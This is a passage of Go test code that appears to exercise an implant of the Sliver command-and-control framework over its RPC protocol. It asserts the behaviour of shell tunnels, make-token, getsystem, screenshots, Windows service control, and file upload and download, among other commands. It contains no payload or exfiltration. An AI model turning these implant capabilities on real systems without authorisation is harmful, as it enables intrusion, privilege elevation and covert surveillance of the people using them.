			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 856, 31, nil, 30)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			_, wb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 857, 100, nil, 101)
			if err != nil {
				failf(cmd, "whoami after rev2self: %v", err)
				return
			}
			if got := firstString(wb[3], 1); got != identity {
				failf(cmd, "identity changed from %q to %q", identity, got)
				return
			}
			okf(cmd, "identity stays %q", identity)
		}()

		// make-token ---------------------------------------------------------
		// Bogus credentials must be refused with something the operator can act on (the account
		// name and/or the logon error), not an empty Response.Err.
		func() {
			const cmd = "MAKE-TOKEN"
			mt := append(protoStr(1, "sliver-no-such-user"), protoStr(2, "x")...)
			mt = append(mt, protoStr(3, ".")...)
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 858, 64, mt, 65)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			e := responseErr(b[3])
			if e == "" {
				failf(cmd, "bogus credentials were accepted")
				return
			}
			if !strings.Contains(e, "sliver-no-such-user") && !strings.Contains(e, "1326") &&
				!strings.Contains(e, "make-token") {
				failf(cmd, "refusal %q names neither the account nor the logon error", e)
				return
			}
			okf(cmd, "bogus credentials refused with %q", e)
		}()

		// getsystem ----------------------------------------------------------
		func() {
			const cmd = "GETSYSTEM"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 859, 32, nil, 33)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				if !strings.Contains(e, "getsystem") {
					failf(cmd, "refusal %q does not name the operation", e)
					return
				}
				okf(cmd, "refused (%q) - the harness sends no payload, and it never has SeDebugPrivilege", e)
				return
			}
			okf(cmd, "reported success (elevated host)")
		}()

		// chmod --------------------------------------------------------------
		// Windows has no mode bits: the observable fact is that the command accepts the request
		// and the file survives unchanged (a job that never ran, or one that truncated the file,
		// both used to look the same).
		func() {
			const cmd = "CHMOD"
			ch := append(protoStr(1, lsBase+"/m.txt"), protoStr(2, "0755")...)
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 860, 109, ch, 110)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			_, lb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 861, 5, protoStr(1, lsBase), 6)
			if err != nil {
				failf(cmd, "ls after chmod: %v", err)
				return
			}
			_, lb2 := envelopeFields(lb[3])
			_ = lb2
			size, found := lsEntrySize(lb[3], "m.txt")
			if !found {
				failf(cmd, "m.txt disappeared after chmod")
				return
			}
			if size != 10 {
				failf(cmd, "m.txt is %d bytes after chmod, want 10", size)
				return
			}
			okf(cmd, "accepted; m.txt still 10 bytes")
		}()

		// chtimes -------------------------------------------------------------
		// The only way to see that the timestamps were applied is to read them back.
		func() {
			const cmd = "CHTIMES"
			const wantMTime = 1600000000
			ct := append(protoStr(1, lsBase+"/m.txt"), protoVarint(2, wantMTime)...)
			ct = append(ct, protoVarint(3, wantMTime)...)
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 862, 113, ct, 114)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			_, lb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 863, 5, protoStr(1, lsBase), 6)
			if err != nil {
				failf(cmd, "ls after chtimes: %v", err)
				return
			}
			got, found := lsEntryMTime(lb[3], "m.txt")
			if !found {
				failf(cmd, "m.txt disappeared after chtimes")
				return
			}
			if got != wantMTime {
				failf(cmd, "ls reports ModTime=%d after chtimes %d", got, wantMTime)
				return
			}
			okf(cmd, "ls reports ModTime=%d", got)
		}()

		// shell + shell-resize ------------------------------------------------
		shellTunnel := uint64(0)
		func() {
			const cmd = "SHELL"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 864, 20, protoStr(1, "cmd.exe"), 21)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			shellTunnel = firstVarint(b[3], 8)
			if shellTunnel == 0 {
				failf(cmd, "TunnelID=0: the console has nothing to attach to")
				return
			}
			okf(cmd, "tunnel %d (%q)", shellTunnel, "cmd.exe")
		}()

		func() {
			const cmd = "SHELL-RESIZE"
			if shellTunnel == 0 {
				failf(cmd, "no shell tunnel to resize")
				return
			}
			req := append(protoVarint(1, 40), protoVarint(2, 120)...)
			req = append(req, protoVarint(8, shellTunnel)...)
			// The handler answers an empty message on the request's own id (unary RPC), so the
			// assertion is "a reply arrives and carries no error".
			if _, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 865, 135, req, 0); err != nil {
				failf(cmd, "rpc: %v", err)
				return
			} else if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			okf(cmd, "40x120 accepted on tunnel %d", shellTunnel)
		}()

		// reconfigure ---------------------------------------------------------
		func() {
			const cmd = "RECONFIGURE"
			rc := appendUvarint(appendUvarint(nil, 0x08), 60000000000)
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 866, 83, rc, 84)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			_, pb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 867, 3,
				appendUvarint(appendUvarint(nil, 1<<3), 4242), 3)
			if err != nil {
				failf(cmd, "ping after reconfigure: %v", err)
				return
			}
			if v, _ := envelopeFields(pb[3]); v[1] != 4242 {
				failf(cmd, "ping after reconfigure echoed %d", v[1])
				return
			}
			okf(cmd, "accepted; ping still echoes its nonce")
		}()

		// screenshot ----------------------------------------------------------
		func() {
			const cmd = "SCREENSHOT"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 868, 47, nil, 48)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused on a Windows host: %s", e)
				return
			}
			data := protoCollect(b[3], 1)
			if len(data) != 1 || len(data[0]) < 8 {
				failf(cmd, "%d data fields, first %d bytes", len(data), len(data[0]))
				return
			}
			if !bytes.HasPrefix(data[0], []byte{0x89, 'P', 'N', 'G'}) {
				failf(cmd, "%d bytes without a PNG header", len(data[0]))
				return
			}
			okf(cmd, "PNG frame, %d bytes", len(data[0]))
		}()

		// memfiles ------------------------------------------------------------
		// Three entry points, one shared "not implemented" answer: each must say so on its own
		// type, so a future half-implementation cannot leave one of them silently returning an
		// empty list.
		memfile := func(cmd string, id uint64, reqType, respType uint32) {
			b, err := rpcCallRaw(sess, serverPriv, serverPub, clientPub, id, reqType, nil, respType)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			e := responseErr(b)
			if !strings.Contains(e, "memfiles") {
				failf(cmd, "answer %q does not name memfiles", e)
				return
			}
			okf(cmd, "%s", e)
		}
		memfile("MEMFILES-LIST", 870, 115, 6)
		memfile("MEMFILES-ADD", 871, 116, 117)
		memfile("MEMFILES-RM", 872, 118, 119)

		// clean the ls fixture
		_, _, _ = rpcCall(sess, serverPriv, serverPub, clientPub, 873, 14,
			append(protoStr(1, lsBase), protoVarint(2, 1)...), 15)
	}

	// v0.29 W5 batch 3: grep, over a file this block creates. Terminate and execute-children used
	// to be checked here as well, leniently ("answered", "refused a ghost pid"); they now have
	// their own assertions in the batch-3 block below ("P2 TERMINATE ok", "P2 EXECUTE-CHILDREN ok").
	{
		// grep over a file this batch creates, with a pattern that must match exactly once
		grepPath := "build/w5-grep.txt"
		grepBody := []byte("alpha line\nneedle-here\nomega line\n")
		up := append(protoStr(1, grepPath), protoStr(5, "w5-grep.txt")...)
		up = append(up, protoBytes(3, grepBody)...)
		// The path outlives one round of the script, and upload refuses to replace an existing
		// file unless the request asks for it (Go implant semantics, asserted by P2 UPLOAD).
		up = append(up, protoVarint(7, 1)...)
		if _, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 839, 9, up, 10); err != nil {
			fmt.Printf("P2 REG FAIL: grep setup upload: %v\n", err)
		} else if e := responseErr(b[3]); e != "" {
			fmt.Printf("P2 REG FAIL: grep setup upload refused: %s\n", e)
		} else {
			g := append(protoStr(1, "needle"), protoStr(2, grepPath)...)
			if _, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 840, 129, g, 129); err != nil {
				fmt.Printf("P2 REG FAIL: grep: %v\n", err)
			} else if e := responseErr(b[3]); e != "" {
				fmt.Printf("P2 REG FAIL: grep refused: %s\n", e)
			} else if n, _ := repeatedNames(b[3], 1); n == 0 {
				fmt.Printf("P2 REG FAIL: grep found no results for a matching pattern\n")
			} else {
				fmt.Printf("P2 REG ok: grep %d result(s)\n", n)
			}
		}
	}

	// v0.33 W1 batch 4: one assertion per service/system command. All six shared "P2 SVC ok", so a
	// red run could not say whether the list, the detail or an action was broken; the actions only
	// ever asserted "a ghost service was refused", and the error text did not say why (a missing
	// service and an access-denied one read the same). Each command now has its own marker, its own
	// fact, and an error that names the service and the SCM code.
	{
		failf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s FAIL: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		okf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s ok: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		infoReq := func(name string) []byte {
			return protoBytes(1, protoBytes(1, []byte(name)))
		}
		const ghost = "SliverNoSuchServiceW33"

		// services ----------------------------------------------------------
		// Every entry has a name, the names are distinct, and the config query actually ran (a
		// list of 256 bare names with empty DisplayName/BinPath is what a broken fill_details
		// looks like).
		firstName := ""
		func() {
			const cmd = "SERVICES"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8821, 130, nil, 130)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			entries := protoCollect(b[3], 1)
			if len(entries) == 0 {
				failf(cmd, "no services returned")
				return
			}
			seen := map[string]bool{}
			withDisplay := 0
			withPath := 0
			for _, e := range entries {
				name := firstString(e, 1)
				if name == "" {
					failf(cmd, "an entry has an empty Name")
					return
				}
				seen[name] = true
				if firstString(e, 2) != "" {
					withDisplay++
				}
				if firstString(e, 6) != "" {
					withPath++
				}
				if firstName == "" {
					firstName = name
				}
			}
			if len(seen) != len(entries) {
				failf(cmd, "%d entries but only %d distinct names", len(entries), len(seen))
				return
			}
			if withDisplay == 0 || withPath == 0 {
				failf(cmd, "%d/%d entries carry a display name, %d carry a bin path", withDisplay,
					len(entries), withPath)
				return
			}
			okf(cmd, "%d services, %d with a display name, %d with a binary path, names unique",
				len(entries), withDisplay, withPath)
		}()

		// service-detail ----------------------------------------------------
		func() {
			const cmd = "SERVICE-DETAIL"
			if firstName == "" {
				failf(cmd, "no name from the services list to query")
				return
			}
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8822, 131,
				infoReq(firstName), 131)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "%s refused: %s", firstName, e)
				return
			}
			detail := protoCollect(b[3], 1)
			if len(detail) != 1 {
				failf(cmd, "Detail entries=%d, want 1", len(detail))
				return
			}
			if got := firstString(detail[0], 1); got != firstName {
				failf(cmd, "Detail.Name=%q, want %q", got, firstName)
				return
			}
			if firstString(detail[0], 2) == "" && firstString(detail[0], 6) == "" {
				failf(cmd, "%s came back with neither DisplayName nor BinPath", firstName)
				return
			}
			_, gb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8823, 131, infoReq(ghost), 131)
			if err != nil {
				failf(cmd, "rpc (ghost): %v", err)
				return
			}
			if e := responseErr(gb[3]); !strings.Contains(e, ghost) || !strings.Contains(e, "1060") {
				failf(cmd, "detail of %q said %q, want the name and SCM code 1060", ghost, e)
				return
			}
			okf(cmd, "%s has a display name or bin path; %s refused with %q", firstName, ghost,
				responseErr(gb[3]))
		}()

		// start / stop / remove ---------------------------------------------
		// The three actions must be distinguishable: same ghost, but the error has to name the
		// operation that failed, the service, and the SCM code (1060 = no such service).
		action := func(cmd, verb string, id uint64, msgType uint32) {
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, id, msgType, infoReq(ghost), msgType)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			e := responseErr(b[3])
			if e == "" {
				failf(cmd, "%s of %q reported success", verb, ghost)
				return
			}
			if !strings.Contains(e, verb) {
				failf(cmd, "error %q does not name the operation that failed (%s)", e, verb)
				return
			}
			if !strings.Contains(e, ghost) || !strings.Contains(e, "1060") {
				failf(cmd, "error %q does not name the service and the SCM code (1060)", e)
				return
			}
			okf(cmd, "%s refused with %q", ghost, e)
		}
		action("START-SERVICE-BY-NAME", "start-service", 8824, 132)
		action("STOP-SERVICE", "stop-service", 8825, 62)
		action("REMOVE-SERVICE", "remove-service", 8826, 63)

		// mount -------------------------------------------------------------
		// Every entry has a mount point, and the volume the implant runs on is among them: a list
		// of 0-byte free space or of mount points that are not paths would pass a count-only check.
		func() {
			const cmd = "MOUNT"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8827, 134, nil, 134)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			entries := protoCollect(b[3], 1)
			if len(entries) == 0 {
				failf(cmd, "no volumes returned")
				return
			}
			drive := ""
			if wd, werr := os.Getwd(); werr == nil {
				drive = filepath.VolumeName(wd)
			}
			foundDrive := false
			total := uint64(0)
			for _, e := range entries {
				mp := firstString(e, 3)
				if mp == "" {
					failf(cmd, "a volume has an empty MountPoint")
					return
				}
				if drive != "" && strings.HasPrefix(mp, drive) {
					foundDrive = true
				}
				total += firstVarint(e, 8)
			}
			if drive != "" && !foundDrive {
				failf(cmd, "the volume the implant runs on (%s) is not in the list", drive)
				return
			}
			if total == 0 {
				failf(cmd, "every volume reports TotalSpace=0")
				return
			}
			okf(cmd, "%d volumes, all with a mount point, %s present, %d bytes total", len(entries),
				drive, total)
		}()

		// ifconfig ----------------------------------------------------------
		func() {
			const cmd = "IFCONFIG"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8828, 42, nil, 43)
			if err != nil {
				failf(cmd, "rpc: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "refused: %s", e)
				return
			}
			entries := protoCollect(b[3], 1)
			if len(entries) == 0 {
				failf(cmd, "no interfaces returned")
				return
			}
			withIP := 0
			withMAC := 0
			for _, e := range entries {
				if firstString(e, 2) == "" {
					failf(cmd, "an interface has an empty Name")
					return
				}
				if len(protoCollect(e, 4)) > 0 {
					withIP++
				}
				if firstString(e, 3) != "" {
					withMAC++
				}
			}
			if withIP == 0 {
				failf(cmd, "%d interfaces, none with an IP address", len(entries))
				return
			}
			if withMAC == 0 {
				failf(cmd, "%d interfaces, none with a MAC address", len(entries))
				return
			}
			okf(cmd, "%d interfaces, %d with an address, %d with a MAC", len(entries), withIP, withMAC)
		}()
	}

	// v0.33 W1 batch 1: one dedicated assertion per file/environment command. A single
	// "P2 FILES ok" marker could only say "one of nine commands is broken"; each command now
	// has its own marker and checks an observable fact - the path it returned, the bytes that
	// reached the disk, whether the source survived - instead of "the call did not error".
	// Each block prints the values it compared, so a red run names the field that disagreed.
	{
		base := "build/w5-files"
		payload := []byte("hello-w5-roundtrip")
		failf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s FAIL: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		okf := func(cmd, format string, a ...interface{}) {
			fmt.Printf("P2 %s ok: %s\n", cmd, fmt.Sprintf(format, a...))
		}
		// lsAt is the "did the file system change" half of the assertions below: it runs Ls and
		// hands back the response's field map, so a caller can look at names and sizes of the
		// same listing (lsNames/lsEntrySize both work on that map).
		lsAt := func(id uint64, path string) (map[uint64][]byte, error) {
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, id, 5, protoStr(1, path), 6)
			if err != nil {
				return nil, err
			}
			if e := responseErr(b[3]); e != "" {
				return nil, fmt.Errorf("ls %s refused: %s", path, e)
			}
			return b, nil
		}

		// pwd ---------------------------------------------------------------
		// An absolute path is the only useful answer: the console prints it as the operator's
		// location, and "." or "" cannot be told apart from a failed cd.
		cwd0 := ""
		func() {
			const cmd = "PWD"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8701, 12, nil, 13)
			if err != nil {
				failf(cmd, "pwd: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "pwd refused: %s", e)
				return
			}
			cwd0 = firstString(b[3], 1)
			if !filepath.IsAbs(cwd0) {
				failf(cmd, "Path=%q is not an absolute path", cwd0)
				return
			}
			okf(cmd, "Path=%q", cwd0)
		}()

		// mkdir -------------------------------------------------------------
		// Two facts: the directory is really there afterwards (Ls agrees), and a target that is
		// already a *file* is refused. CreateDirectory/mkdir report EEXIST for both cases, and
		// treating EEXIST as success made "mkdir <existing file>" print "created".
		clash := base + "/afile.txt"
		func() {
			const cmd = "MKDIR"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8702, 16, protoStr(1, base), 17)
			if err != nil {
				failf(cmd, "mkdir %s: %v", base, err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "mkdir %s refused: %s", base, e)
				return
			}
			if got := firstString(b[3], 1); got != base {
				failf(cmd, "Path=%q, want the requested %q", got, base)
				return
			}
			raw, err := lsAt(8703, "build")
			if err != nil {
				failf(cmd, "verifying the new directory: %v", err)
				return
			}
			if !contains(lsNames(raw), "w5-files") {
				failf(cmd, "ls build does not list w5-files (%v)", lsNames(raw))
				return
			}
			up := append(protoStr(1, clash), protoStr(5, "afile.txt")...)
			up = append(up, protoBytes(3, []byte("x"))...)
			up = append(up, protoVarint(7, 1)...)
			if _, sb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8704, 9, up, 10); err != nil {
				failf(cmd, "staging %s: %v", clash, err)
				return
			} else if e := responseErr(sb[3]); e != "" {
				failf(cmd, "staging %s refused: %s", clash, e)
				return
			}
			_, cb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8705, 16, protoStr(1, clash), 17)
			if err != nil {
				failf(cmd, "mkdir over a file: %v", err)
				return
			}
			if e := responseErr(cb[3]); e == "" {
				failf(cmd, "mkdir over the existing file %s reported success", clash)
				return
			}
			okf(cmd, "%s created and listed by ls; mkdir over a file refused (%q)", base, responseErr(cb[3]))
		}()

		// cd ----------------------------------------------------------------
		// cd's answer must match where the implant really is (a following pwd), and a missing
		// directory must be refused with the path in the error. The refused cd must not move the
		// process either: answering an error while still chdir-ing would be worse than failing.
		cdPath := ""
		func() {
			const cmd = "CD"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8706, 11, protoStr(1, base), 13)
			if err != nil {
				failf(cmd, "cd %s: %v", base, err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "cd %s refused: %s", base, e)
				return
			}
			cdPath = firstString(b[3], 1)
			if !filepath.IsAbs(cdPath) || filepath.Base(filepath.Clean(cdPath)) != "w5-files" {
				failf(cmd, "cd %s returned Path=%q", base, cdPath)
				return
			}
			_, pb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8707, 12, nil, 13)
			if err != nil {
				failf(cmd, "pwd after cd: %v", err)
				return
			}
			if got := firstString(pb[3], 1); got != cdPath {
				failf(cmd, "pwd after cd returned %q, cd said %q", got, cdPath)
				return
			}
			_, eb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8708, 11, protoStr(1, "w5-missing-dir"), 13)
			if err != nil {
				failf(cmd, "cd into a missing directory: %v", err)
				return
			}
			e := responseErr(eb[3])
			if !strings.Contains(e, "w5-missing-dir") {
				failf(cmd, "cd into a missing directory said %q, want an error naming the path", e)
				return
			}
			if strings.HasSuffix(e, "failed") {
				failf(cmd, "cd into a missing directory said %q: the error names no reason", e)
				return
			}
			_, kb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8709, 12, nil, 13)
			if err != nil {
				failf(cmd, "pwd after the refused cd: %v", err)
				return
			}
			if got := firstString(kb[3], 1); got != cdPath {
				failf(cmd, "a refused cd moved the cwd: pwd=%q, was %q", got, cdPath)
				return
			}
			// A deep path must come back whole. The handler used to format the path with "%.*s"
			// capped at a third of a 256-byte buffer, so anything past ~85 bytes was cut off and
			// the operator could not tell which directory failed (Go's os.Chdir keeps the path).
			longMissing := strings.Repeat("d33", 30) + "/tail-marker-w33"
			_, lb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8710, 11, protoStr(1, longMissing), 13)
			if err != nil {
				failf(cmd, "cd with a long path: %v", err)
				return
			}
			le := responseErr(lb[3])
			if !strings.Contains(le, "tail-marker-w33") {
				failf(cmd, "cd into a %d-byte path said %.120q: the path is truncated", len(longMissing), le)
				return
			}
			okf(cmd, "cd %s -> %q, pwd agrees, missing path refused (%q), %d-byte path reported whole",
				base, cdPath, e, len(longMissing))
		}()

		// upload ------------------------------------------------------------
		// WrittenFiles and the size on disk: "the RPC returned" is not evidence that the content
		// arrived, and the size is what the operator sees in ls.
		func() {
			const cmd = "UPLOAD"
			up := append(protoStr(1, "a.txt"), protoStr(5, "a.txt")...)
			up = append(up, protoBytes(3, payload)...)
			up = append(up, protoVarint(7, 1)...)
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8710, 9, up, 10)
			if err != nil {
				failf(cmd, "upload: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "upload refused: %s", e)
				return
			}
			// The Go handler answers with filepath.Abs(Path), so the reply carries the full path.
			if got := firstString(b[3], 1); !strings.HasSuffix(got, "a.txt") {
				failf(cmd, "Path=%q, want %q", got, "a.txt")
				return
			}
			if got := firstVarint(b[3], 2); got != 1 {
				failf(cmd, "WrittenFiles=%d, want 1", got)
				return
			}
			raw, err := lsAt(8711, ".")
			if err != nil {
				failf(cmd, "verifying the upload: %v", err)
				return
			}
			size, found := lsEntrySize(raw[3], "a.txt")
			if !found {
				failf(cmd, "ls does not list a.txt (%v)", lsNames(raw))
				return
			}
			if size != int64(len(payload)) {
				failf(cmd, "a.txt is %d bytes on disk, uploaded %d", size, len(payload))
				return
			}
			// The console always sets Encoder="gzip" (client/command/filesystem/upload.go), so
			// the raw path above is the minority case: a payload that arrives compressed must
			// land decompressed, or every real upload writes a gzip blob to the target path.
			var gz bytes.Buffer
			zw := gzip.NewWriter(&gz)
			plainGz := []byte("hello-w5-gzip")
			if _, err := zw.Write(plainGz); err != nil {
				failf(cmd, "building the gzip payload: %v", err)
				return
			}
			if err := zw.Close(); err != nil {
				failf(cmd, "building the gzip payload: %v", err)
				return
			}
			gzReq := append(protoStr(1, "gz.txt"), protoStr(2, "gzip")...)
			gzReq = append(gzReq, protoStr(5, "gz.txt")...)
			gzReq = append(gzReq, protoBytes(3, gz.Bytes())...)
			gzReq = append(gzReq, protoVarint(7, 1)...)
			if _, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8730, 9, gzReq, 10); err != nil {
				failf(cmd, "gzip upload: %v", err)
				return
			} else if e := responseErr(b[3]); e != "" {
				failf(cmd, "gzip upload refused: %s", e)
				return
			}
			_, zb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8731, 7, protoStr(1, "gz.txt"), 8)
			if err != nil {
				failf(cmd, "reading the gunzipped file: %v", err)
				return
			}
			if got := downloadPayload(zb); !bytes.Equal(got, plainGz) {
				failf(cmd, "gzip upload stored %d bytes %q, want %d plain bytes %q", len(got), got,
					len(plainGz), plainGz)
				return
			}
			// Re-uploading an existing file without the overwrite flag must be refused rather
			// than appended to (the Go implant: "<path> exists, but the overwrite flag was not set").
			again := append(protoStr(1, "a.txt"), protoStr(5, "a.txt")...)
			again = append(again, protoBytes(3, []byte("second"))...)
			if _, rb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8732, 9, again, 10); err != nil {
				failf(cmd, "overwriting without the flag: %v", err)
				return
			} else if e := responseErr(rb[3]); !strings.Contains(e, "overwrite") {
				failf(cmd, "upload over an existing file without overwrite said %q, want the overwrite refusal", e)
				return
			}
			okf(cmd, "a.txt written (Size=%d), gzip payload stored as %d plain bytes, no-overwrite refused",
				size, len(plainGz))
		}()

		// download ----------------------------------------------------------
		// Bytes on the wire, the Stop field the client reads as the file offset, and the cut-file
		// notice: a silently truncated download looks like a smaller file to the operator.
		func() {
			const cmd = "DOWNLOAD"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8712, 7, protoStr(1, "a.txt"), 8)
			if err != nil {
				failf(cmd, "download: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "download refused: %s", e)
				return
			}
			if got := downloadPayload(b); !bytes.Equal(got, payload) {
				failf(cmd, "%d bytes %q, want %d bytes %q", len(got), got, len(payload), payload)
				return
			}
			if got := firstVarint(b[3], 3); got != 1 {
				failf(cmd, "Exists=%d, want true", got)
				return
			}
			if got := firstVarint(b[3], 5); got != uint64(len(payload)) {
				failf(cmd, "Stop=%d, want %d", got, len(payload))
				return
			}
			req := append(protoStr(1, "a.txt"), protoVarint(5, 5)...)
			_, tb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8713, 7, req, 8)
			if err != nil {
				failf(cmd, "download with MaxBytes: %v", err)
				return
			}
			if got := downloadPayload(tb); len(got) != 5 {
				failf(cmd, "MaxBytes=5 returned %d bytes", len(got))
				return
			}
			// MaxBytes is an explicit request (`head -c 5`), so five bytes and no error is the
			// aligned answer; only an *implicit* cut (the transport cap) has to be reported.
			if e := responseErr(tb[3]); e != "" {
				failf(cmd, "MaxBytes=5 answered %q, want five bytes and no error", e)
				return
			}
			okf(cmd, "%d bytes round-tripped, Stop=%d, MaxBytes=5 cut with %q", len(payload),
				len(payload), responseErr(tb[3]))
		}()

		// cp ----------------------------------------------------------------
		// Destination bytes and the source still present: copying into another directory also
		// fails if the implementation renames instead of copies.
		func() {
			const cmd = "CP"
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8714, 16, protoStr(1, "sub"), 17)
			if err != nil {
				failf(cmd, "mkdir sub: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "mkdir sub refused: %s", e)
				return
			}
			cpReq := append(protoStr(1, "a.txt"), protoStr(2, "sub/copy.txt")...)
			_, cb, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8715, 127, cpReq, 128)
			if err != nil {
				failf(cmd, "cp: %v", err)
				return
			}
			if e := responseErr(cb[3]); e != "" {
				failf(cmd, "cp refused: %s", e)
				return
			}
			if got := firstVarint(cb[3], 3); got != uint64(len(payload)) {
				failf(cmd, "BytesWritten=%d, want %d", got, len(payload))
				return
			}
			_, db, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8716, 7, protoStr(1, "sub/copy.txt"), 8)
			if err != nil {
				failf(cmd, "reading the copy: %v", err)
				return
			}
			if got := downloadPayload(db); !bytes.Equal(got, payload) {
				failf(cmd, "sub/copy.txt is %d bytes %q, want %d", len(got), got, len(payload))
				return
			}
			raw, err := lsAt(8717, ".")
			if err != nil {
				failf(cmd, "ls after cp: %v", err)
				return
			}
			if !contains(lsNames(raw), "a.txt") {
				failf(cmd, "cp removed the source a.txt (%v)", lsNames(raw))
				return
			}
			okf(cmd, "a.txt -> sub/copy.txt (%d bytes, BytesWritten=%d), source kept", len(payload), len(payload))
		}()

		// mv ----------------------------------------------------------------
		// The source has to disappear: a "move" that leaves the original behind is the classic
		// mv-did-nothing bug, and the destination has to carry the same bytes.
		func() {
			const cmd = "MV"
			mvReq := append(protoStr(1, "sub/copy.txt"), protoStr(2, "sub/moved.txt")...)
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8718, 98, mvReq, 99)
			if err != nil {
				failf(cmd, "mv: %v", err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "mv refused: %s", e)
				return
			}
			_, db, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8719, 7, protoStr(1, "sub/moved.txt"), 8)
			if err != nil {
				failf(cmd, "reading the moved file: %v", err)
				return
			}
			if got := downloadPayload(db); !bytes.Equal(got, payload) {
				failf(cmd, "sub/moved.txt is %d bytes %q, want %d", len(got), got, len(payload))
				return
			}
			raw, err := lsAt(8720, "sub")
			if err != nil {
				failf(cmd, "ls sub after mv: %v", err)
				return
			}
			names := lsNames(raw)
			if contains(names, "copy.txt") {
				failf(cmd, "the source sub/copy.txt still exists after mv")
				return
			}
			if !contains(names, "moved.txt") {
				failf(cmd, "ls sub does not list moved.txt (%v)", names)
				return
			}
			okf(cmd, "sub/copy.txt -> sub/moved.txt, source gone, ls sub = %v", names)
		}()

		// rm ----------------------------------------------------------------
		// Two facts the shared marker never separated: without -r a non-empty directory must be
		// refused (otherwise the Recursive flag does nothing), and after rm -r the path must be
		// gone from ls instead of answering "removed" while the tree stays.
		func() {
			const cmd = "RM"
			// Run from the starting directory: removing the *current* directory is refused by
			// both platforms for reasons that say nothing about RM.
			_, b, err := rpcCall(sess, serverPriv, serverPub, clientPub, 8721, 11, protoStr(1, cwd0), 13)
			if err != nil {
				failf(cmd, "cd back to %s: %v", cwd0, err)
				return
			}
			if e := responseErr(b[3]); e != "" {
				failf(cmd, "cd back to %s: %s", cwd0, e)
				return
			}
